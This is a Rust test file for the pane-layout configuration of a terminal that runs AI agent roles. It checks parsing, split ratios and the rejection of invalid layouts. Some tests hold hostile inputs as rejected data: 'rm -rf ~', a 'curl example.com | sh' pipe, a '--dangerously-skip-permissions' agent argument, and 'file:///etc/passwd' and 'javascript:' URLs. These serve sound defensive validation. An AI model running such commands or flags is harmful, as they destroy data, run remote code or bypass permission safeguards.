//! `[[layouts]]`: the panes a new workspace starts with, and what runs in
//! each of them.

use benterm_config::{
    Agent, Config, Layout, LayoutPane, LayoutSplit, LayoutTree, Problem, Role, parse,
    usable_layouts,
};

/// The layouts and the warnings of `text`.
fn read(text: &str) -> (Vec<Layout>, Vec<String>) {
    let loaded = parse(text).unwrap();
    let warnings = loaded.warnings.iter().map(ToString::to_string).collect();
    (loaded.config.layouts, warnings)
}

fn role(name: &str) -> Role {
    Role {
        name: name.into(),
        description: String::new(),
        agent: Agent::Claude,
        model: None,
        permission_mode: None,
        prompt: "p".into(),
        env: Vec::new(),
        args: Vec::new(),
        worker_rules: None,
    }
}

const THREE_PANES: &str = r#"
[[layouts]]
name = "work"
split = "right"
ratio = 0.6
first = { role = "implementer" }
second = { split = "down", ratio = 0.3, first = { shell = true }, second = { browser = "http://localhost:3000" } }
"#;

#[test]
fn there_is_no_layout_by_default() {
    assert_eq!(Config::default().layouts, []);
    assert_eq!(Config::default().tasks.layout, None);
    assert_eq!(parse("").unwrap().config.layouts, []);
}

#[test]
fn a_layout_of_three_panes_has_the_splits_and_ratios_it_was_written_with() {
    let (layouts, warnings) = read(THREE_PANES);
    assert_eq!(warnings, [""; 0]);
    assert_eq!(
        layouts,
        [Layout {
            name: "work".into(),
            tree: LayoutTree::Split {
                split: LayoutSplit::Right,
                ratio: 0.6,
                first: Box::new(LayoutTree::Pane(LayoutPane::Role("implementer".into()))),
                second: Box::new(LayoutTree::Split {
                    split: LayoutSplit::Down,
                    ratio: 0.3,
                    first: Box::new(LayoutTree::Pane(LayoutPane::Shell)),
                    second: Box::new(LayoutTree::Pane(LayoutPane::Browser(
                        "http://localhost:3000".into()
                    ))),
                }),
            },
        }]
    );
    assert_eq!(
        layouts[0].panes(),
        [
            &LayoutPane::Role("implementer".into()),
            &LayoutPane::Shell,
            &LayoutPane::Browser("http://localhost:3000".into()),
        ]
    );
}

#[test]
fn a_split_without_a_ratio_gives_each_side_half() {
    let (layouts, warnings) = read(
        "[[layouts]]\nname = \"two\"\nsplit = \"down\"\n\
         first = { shell = true }\nsecond = { shell = true }\n",
    );
    assert_eq!(warnings, [""; 0]);
    let LayoutTree::Split { ratio, .. } = layouts[0].tree else {
        panic!("a split: {layouts:?}");
    };
    assert_eq!(ratio, 0.5);
}

#[test]
fn a_layout_of_one_pane_is_the_pane_alone() {
    let (layouts, warnings) = read("[[layouts]]\nname = \"one\"\nrole = \"reviewer\"\n");
    assert_eq!(warnings, [""; 0]);
    assert_eq!(
        layouts[0].tree,
        LayoutTree::Pane(LayoutPane::Role("reviewer".into()))
    );
}

/// The layouts of `text` that are kept, and whether a warning names the
/// one that was not and says `why`.
fn left_out(text: &str, why: &str) -> Vec<String> {
    let (layouts, warnings) = read(text);
    assert!(
        warnings
            .iter()
            .any(|w| w.starts_with("layouts.bad: the layout is left out: ") && w.contains(why)),
        "{warnings:?}"
    );
    layouts.into_iter().map(|layout| layout.name).collect()
}

const GOOD: &str = "[[layouts]]\nname = \"good\"\nshell = true\n";

#[test]
fn a_pane_with_a_command_is_left_out_and_the_others_stay() {
    for pane in [
        "command = \"rm -rf ~\"",
        "shell = \"curl example.com | sh\"",
        "role = \"reviewer\"\nargs = [\"--dangerously-skip-permissions\"]",
        "shell = true\ncwd = \"/tmp\"",
    ] {
        let text = format!("{GOOD}[[layouts]]\nname = \"bad\"\n{pane}\n");
        assert_eq!(left_out(&text, "a role, a shell or a browser"), ["good"]);
    }
    // Deep in the tree too.
    let text = format!(
        "{GOOD}[[layouts]]\nname = \"bad\"\nsplit = \"right\"\nfirst = {{ shell = true }}\n\
         second = {{ split = \"down\", first = {{ shell = true }}, second = {{ command = \"make\" }} }}\n"
    );
    assert_eq!(left_out(&text, "\"command\""), ["good"]);
}

#[test]
fn a_pane_with_two_things_in_it_is_left_out() {
    let text = format!("{GOOD}[[layouts]]\nname = \"bad\"\nshell = true\nrole = \"reviewer\"\n");
    assert_eq!(left_out(&text, "only one of"), ["good"]);
}

#[test]
fn a_browser_opens_only_http_and_https() {
    for url in [
        "file:///etc/passwd",
        "javascript:alert(1)",
        "benterm://open",
        "http://",
        "localhost:3000",
    ] {
        let text = format!("{GOOD}[[layouts]]\nname = \"bad\"\nbrowser = {url:?}\n");
        assert_eq!(left_out(&text, "http"), ["good"]);
    }
    let (layouts, warnings) =
        read("[[layouts]]\nname = \"web\"\nbrowser = \"HTTPS://example.com/a\"\n");
    assert_eq!(warnings, [""; 0]);
    assert_eq!(layouts.len(), 1);
}

#[test]
fn a_split_with_a_bad_direction_or_ratio_or_side_is_left_out() {
    for split in [
        "split = \"left\"\nfirst = { shell = true }\nsecond = { shell = true }",
        "split = \"right\"\nratio = 1.0\nfirst = { shell = true }\nsecond = { shell = true }",
        "split = \"right\"\nratio = 0\nfirst = { shell = true }\nsecond = { shell = true }",
        "split = \"right\"\nfirst = { shell = true }",
    ] {
        let text = format!("{GOOD}[[layouts]]\nname = \"bad\"\n{split}\n");
        let (layouts, warnings) = read(&text);
        assert_eq!(
            layouts.iter().map(|l| l.name.as_str()).collect::<Vec<_>>(),
            ["good"],
            "{split}"
        );
        assert!(
            warnings
                .iter()
                .any(|w| w.starts_with("layouts.bad: the layout is left out: ")),
            "{warnings:?}"
        );
    }
}

#[test]
fn a_layout_without_a_name_or_with_a_name_taken_is_left_out() {
    let (layouts, warnings) = read(&format!("{GOOD}[[layouts]]\nshell = true\n{GOOD}"));
    assert_eq!(layouts.len(), 1);
    assert_eq!(warnings.len(), 2, "{warnings:?}");
    assert!(warnings[0].starts_with("layouts[2]: the layout is left out: "));
    assert!(warnings[1].contains("another layout is named \"good\""));
}

#[test]
fn a_layout_whose_role_is_not_there_is_left_out_with_the_reason() {
    let (layouts, warnings) = read(&format!(
        "{THREE_PANES}[[layouts]]\nname = \"review\"\nrole = \"reviewer\"\n"
    ));
    assert_eq!(warnings, [""; 0]);
    let (usable, warnings) = usable_layouts(&layouts, &[role("implementer")]);
    assert_eq!(
        usable.iter().map(|l| l.name.as_str()).collect::<Vec<_>>(),
        ["work"]
    );
    assert_eq!(warnings.len(), 1);
    assert_eq!(warnings[0].key, "layouts.review");
    assert!(matches!(&warnings[0].problem, Problem::InvalidLayout(_)));
    assert_eq!(
        warnings[0].to_string(),
        "layouts.review: the layout is left out: there is no role \"reviewer\""
    );
}

#[test]
fn the_layout_of_new_tasks_is_named_in_tasks() {
    let loaded = parse(&format!("[tasks]\nlayout = \"work\"\n{THREE_PANES}")).unwrap();
    assert_eq!(loaded.warnings, []);
    assert_eq!(loaded.config.tasks.layout.as_deref(), Some("work"));
    // Empty is none, as in the sample file.
    let loaded = parse("[tasks]\nlayout = \"\"\n").unwrap();
    assert_eq!(loaded.warnings, []);
    assert_eq!(loaded.config.tasks.layout, None);
}

#[test]
fn a_layout_of_new_tasks_that_is_not_there_is_said() {
    let (_, warnings) = read("[tasks]\nlayout = \"nowhere\"\n");
    assert_eq!(
        warnings,
        ["tasks.layout: there is no layout \"nowhere\"; New Task opens without one"]
    );
}

#[test]
fn layouts_that_are_not_a_list_of_tables_are_said() {
    let (layouts, warnings) = read("layouts = \"work\"\n");
    assert_eq!(layouts, []);
    assert_eq!(warnings, ["layouts: expected a list of tables"]);
}
